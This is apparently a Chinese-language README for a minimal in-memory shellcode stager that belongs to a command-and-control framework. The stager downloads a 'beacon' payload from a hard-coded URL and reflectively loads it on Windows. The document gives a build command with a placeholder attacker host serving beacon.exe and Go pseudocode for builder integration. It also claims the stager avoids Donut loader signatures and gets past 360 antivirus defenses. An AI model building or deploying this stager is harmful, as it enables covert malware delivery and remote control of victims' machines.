# 极简分阶段 shellcode（stage1）——替代 Donut / C 加载器

> 归属：TCP 监听器（tcplistener）的可选投放工具包。
> 仓库不提交编译产物（`stage1.bin` / `stage1.hex` 属可复现构建产物，见 `.gitignore`），
> 用下方「编译」一节在本地生成。

## 产物

| 文件 | 大小 | 说明 |
|---|---|---|
| `stage1.bin` | 约 2 KB | 平坦 x64 PIC shellcode，入口在偏移 0 |
| `stage1.hex` | 约 4 KB | 与平台 shellcode 产物同格式的 hex 文本 |

同一份 Go beacon 用 Donut 生成时约 6 MB（Donut 自己的 loader + 内嵌 PE），
本 stage1 只有约 2 KB，且不含 Donut 的 loader 特征。

## 原理

- **无 CRT / 无导入表 / 无 Donut**：
  - 通过 PEB → `InLoadOrderModuleList` 找到 kernel32，解析导出表拿
    `LoadLibraryA / GetProcAddress / VirtualAlloc / CreateThread`；
  - `LoadLibraryA("wininet.dll")` 拉 `InternetOpenA / InternetOpenUrlA / InternetReadFile`；
- 运行时从编译期写入的 URL 下载 stage-2 到内存（不落盘）；
- stage-2 是 **PE**：内存映射（头/节、DIR64 重定位、IAT 修复），用 Go 运行时栈桩
  （`[rsp]=argc=0`、`[rsp+8]=argv=NULL`）起线程执行入口；
- stage-2 是**裸 shellcode**：直接 `VirtualAlloc` + `CreateThread`；
- 线程创建后进入 `pause` 自旋，保证宿主/加载器回收内存前 stage-1 仍有效。

## 编译

```sh
# 需要 Linux x86_64 gcc/ld/objcopy（无需 mingw）
# 第二个参数替换成你自己的 stage-2 下载地址（编译期写死 URL）
sh build_stage1.sh stage1.c stage1.bin 'http://<YOUR-HOST>:<PORT>/payload/beacon.exe'
```

生成的 `stage1.bin` 可用 `objcopy` / 脚本再转成 `stage1.hex`（与平台 shellcode
产物同格式的纯 hex 文本）。Windows API 指针用 `__attribute__((ms_abi))` 标注，
保证在 Linux 上编译出的代码仍按 Windows x64 调用约定（RCX/RDX/R8/R9）传参。

## 与平台/自有 loader 的集成

1. **自有 shellcode loader**：直接把 `stage1.bin` / `stage1.hex` 当普通 shellcode 加载
   （VirtualAlloc RWX → 拷贝 → CreateThread；或注入到目标进程）。
2. **平台 builder**（`internal/httpworker/builder/shellcode.go`）：
   - `ShellcodeStager()` 目前是「C stager 编成 exe → `donutShellcode(exe)`」；
   - 改成直接编译本 C（gcc/ld/objcopy）即可去掉 Donut：
     ```go
     // 伪代码
     url := fmt.Sprintf("http://%s:%s/api/v1%s", b.ResourceServer, b.ResourcePort, b.Data[routes.IdxStage])
     out, err := compileStage1(b.Stage1CSource, url) // gcc+ld+objcopy
     return &Shellcode{Filename: "stage1.hex", Data: hex.EncodeToString(out)}, nil
     ```
   - 若要保留文件节点 RAPI[5] 的分段/CRC 协议，可把原 `ShellCode/C/shellcode.c`
     里的下载逻辑移植进本文件的 `my_memcpy`/HTTP 部分（会增加约 2–4 KB）。
3. **TCP 监听器**：其 `windows_shellcode` 产物是 **PE 镜像 hex**（不是 Donut），
   由后门自带反射加载；如果要换成短 stager，需要监听器 builder 源码，或者自己用
   shellcode loader 加载 `stage1.hex` 并在可控 HTTP 服务上托管 stage-2 PE。

## 实测

- Win7 x64：加载 `stage1.bin` → 下载约 6 MB beacon PE → 反射加载 → 上线，
  `whoami` 正常。
- Win10 + 360 主动防御：同样加载 → 上线；测试环境防火墙只阻断 80/443，自定义
  下载端口不受影响。

## 注意事项

- URL 是明文（可改成加密/编码字符串，或走 HTTPS）；
- `InternetOpenA` 默认走系统代理（PRECONFIG），如需直连改成
  `INTERNET_OPEN_TYPE_DIRECT(1)`；
- PE 加载器只处理 PE32+、DIR64 重定位、导入 DLL（Go beacon 只导 kernel32）；
  不处理 TLS 回调/异常目录（Go 不需要）；
- 若目标阶段-2 是 .NET/其它 PE，建议换成 Donut 或补 TLS/SEH 处理。
